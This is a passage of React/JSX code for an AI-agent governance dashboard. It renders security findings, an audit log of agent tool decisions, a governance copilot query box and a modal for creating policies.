                <div className="text-gray-400 text-xs">Location: <code className="text-cyan-300">{f.location}</code> | Category: <strong className="text-purple-300">{f.category}</strong></div>
                <p className="text-gray-300 text-xs leading-relaxed">{f.description}</p>
                <div className="p-2.5 rounded-lg bg-gray-900 border border-gray-850 text-gray-400 text-[11px] flex justify-between items-center">
                  <span>Recommendation: {f.recommendation}</span>
                  <button
                    onClick={() => setIsCreatePolicyModalOpen(true)}
                    className="px-3 py-1 rounded bg-purple-950 text-purple-300 border border-purple-500/30 hover:text-white font-bold"
                  >
                    Fix via Policy
                  </button>
                </div>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* TAB: AUDIT LOG STREAM */}
      {activeTab === 'AUDIT' && (
        <div className="glass-card p-6 border-purple-500/20 space-y-4 font-mono text-xs">
          <div className="flex items-center justify-between border-b border-gray-800 pb-3">
            <h3 className="text-sm font-bold text-white uppercase flex items-center gap-2">
              <FileText className="w-4 h-4 text-purple-400" /> Audit Log Event Stream
            </h3>
            <span className="text-cyan-300 font-bold">{auditEvents.length} Events Recorded</span>
          </div>

          <div className="space-y-2.5">
            {auditEvents.map((evt) => (
              <div key={evt.id} className="p-3.5 rounded-xl bg-gray-950 border border-gray-800 space-y-1 font-mono text-xs">
                <div className="flex items-center justify-between font-bold">
                  <div className="flex items-center gap-2 text-white">
                    <Bot className="w-4 h-4 text-cyan-400" /> {evt.agentName}
                    <span className="text-gray-500 text-[10px]">({evt.timestamp})</span>
                  </div>
                  <span className={`px-2 py-0.5 rounded text-[9px] font-bold ${
                    evt.decision === 'ALLOW' ? 'bg-emerald-950 text-emerald-300 border border-emerald-500/40' :
                    evt.decision === 'BLOCK' ? 'bg-rose-950 text-rose-300 border border-rose-500/40' :
                    'bg-amber-950 text-amber-300 border border-amber-500/40'
                  }`}>
                    {evt.decision}
                  </span>
                </div>
                <div className="text-gray-300">Tool: <code>{evt.toolName}</code> | Target Resource: <code className="text-purple-300">{evt.resource}</code></div>
                <div className="text-gray-500 text-[10px] flex justify-between pt-1 border-t border-gray-900">
                  <span>Policy Matched: {evt.policyName}</span>
                  <span>Reason: {evt.reasons}</span>
                </div>
              </div>
            ))}
          </div>
        </div>
      )}

      {/* TAB 5: AI GOVERNANCE COPILOT */}
      {activeTab === 'COPILOT' && (
        <div className="glass-card p-6 border-purple-500/30 space-y-4 font-mono text-xs bg-[#08091a]">
          <h3 className="text-sm font-bold text-white uppercase flex items-center gap-2 border-b border-gray-800 pb-3">
            <Zap className="w-4 h-4 text-purple-400" /> AI Governance Copilot Assistant
          </h3>

          <div className="space-y-2">
            <label className="text-gray-300 font-bold">Ask Governance Query:</label>
            <textarea
              rows={3}
              value={copilotQuery}
              onChange={(e) => setCopilotQuery(e.target.value)}
              className="w-full p-3 rounded-xl bg-gray-950 border border-gray-800 text-white outline-none focus:border-purple-500/50"
            />
          </div>

          <button
            onClick={handleCopilotSubmit}
            className="px-5 py-2.5 rounded-xl bg-purple-600 hover:bg-purple-500 text-white font-bold"
          >
            Ask Governance Assistant
          </button>

          {copilotResponse && (
            <div className="p-4 rounded-xl bg-gray-950 border border-purple-500/30 text-purple-300 whitespace-pre-wrap">
              {copilotResponse}
            </div>
          )}
        </div>
      )}

      {/* MODAL 1: CREATE POLICY */}
      {isCreatePolicyModalOpen && (
        <div className="fixed inset-0 bg-black/80 backdrop-blur-md z-50 flex items-center justify-center p-4">
          <div className="glass-card w-full max-w-md p-6 border-purple-500/40 space-y-4 font-mono text-xs text-left bg-[#090b1e]">
            <div className="flex items-center justify-between border-b border-gray-800 pb-3">
              <h3 className="text-sm font-bold text-white flex items-center gap-2">
                + Create Governance Policy
              </h3>
              <button onClick={() => setIsCreatePolicyModalOpen(false)} className="text-gray-400 hover:text-white font-bold">
                ✕
              </button>
            </div>

            <div className="space-y-3">
              <div className="space-y-1">
                <label className="text-gray-300 font-bold">Policy Name:</label>
                <input
                  type="text"
                  value={newPolicyName}
                  onChange={(e) => setNewPolicyName(e.target.value)}
                  className="w-full p-2.5 rounded-xl bg-gray-950 border border-gray-800 text-cyan-300 outline-none"
                />
              </div>

              <div className="space-y-1">
                <label className="text-gray-300 font-bold">Description:</label>
                <textarea
                  rows={2}
                  value={newPolicyDesc}
                  onChange={(e) => setNewPolicyDesc(e.target.value)}
                  className="w-full p-2.5 rounded-xl bg-gray-950 border border-gray-800 text-gray-300 outline-none"
                />
              </div>
            </div>

            <div className="flex justify-end gap-2 pt-2">
              <button
                onClick={() => setIsCreatePolicyModalOpen(false)}
                className="px-4 py-2 rounded-xl bg-gray-900 text-gray-300 font-bold"
              >
                Cancel
              </button>
              <button
                onClick={handleCreatePolicy}
                className="px-4 py-2 rounded-xl bg-purple-600 hover:bg-purple-500 text-white font-bold"
              >
                Create Policy Object
              </button>
            </div>
          </div>
        </div>
      )}
    </div>
  );
};
